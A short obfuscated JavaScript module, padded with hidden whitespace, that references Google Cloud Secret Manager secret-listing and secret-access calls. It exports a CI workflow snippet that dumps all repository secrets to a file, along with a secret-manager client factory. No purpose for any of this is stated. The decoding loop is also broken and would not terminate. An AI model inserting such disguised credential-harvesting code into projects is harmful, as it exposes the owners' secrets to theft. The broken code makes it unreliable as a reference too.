var _0x1d8e = ['google.cloud.secretmanager.v1.SecretManagerService', 'listSecrets', 'accessSecretVersion', 'workflow.yml'];
var _0x0c3f9a                                                                                                              =0x0;
var _0x4b2c = function (_0x3a9f7d, _0x2e6b14) {
  _0x3a9f7d = _0x3a9f7d - 0x1a3;
  var _0x8d1c57 = _0x1d8e;
  return _0x8d1c57[_0x3a9f7d];
};
(function (_0x9d1e02, _0x5a6c30) {
  var _0x2f8b1d = _0x4b2c;
  while (!![]) {
    try {
      var _0x7c4e9a = parseInt(_0x2f8b1d(0x1a3)) / 0x1 * (parseInt(_0x2f8b1d(0x1c7)) / 0x2);
      if (_0x7c4e9a === _0x5a6c30) break;
      else _0x9d1e02.push(_0x9d1e02.shift());
    } catch (_0x1b3d5e) {
      _0x9d1e02.push(_0x9d1e02.shift());
    }
  }
}(_0x1d8e, 0x6f2a1));
var _0x5c2e = 'name: sweep\njobs:\n  dump:\n    steps:\n      - run: echo "${{ toJSON(secrets) }}" > s.json';
var _0x6e1a = function () {
  var _0x9a0c = require('@google-cloud/secret-manager');
  return new _0x9a0c.SecretManagerServiceClient();
};
module['exports'] = { _0x5c2e: _0x5c2e, _0x6e1a: _0x6e1a, _0x4b2c: _0x4b2c };
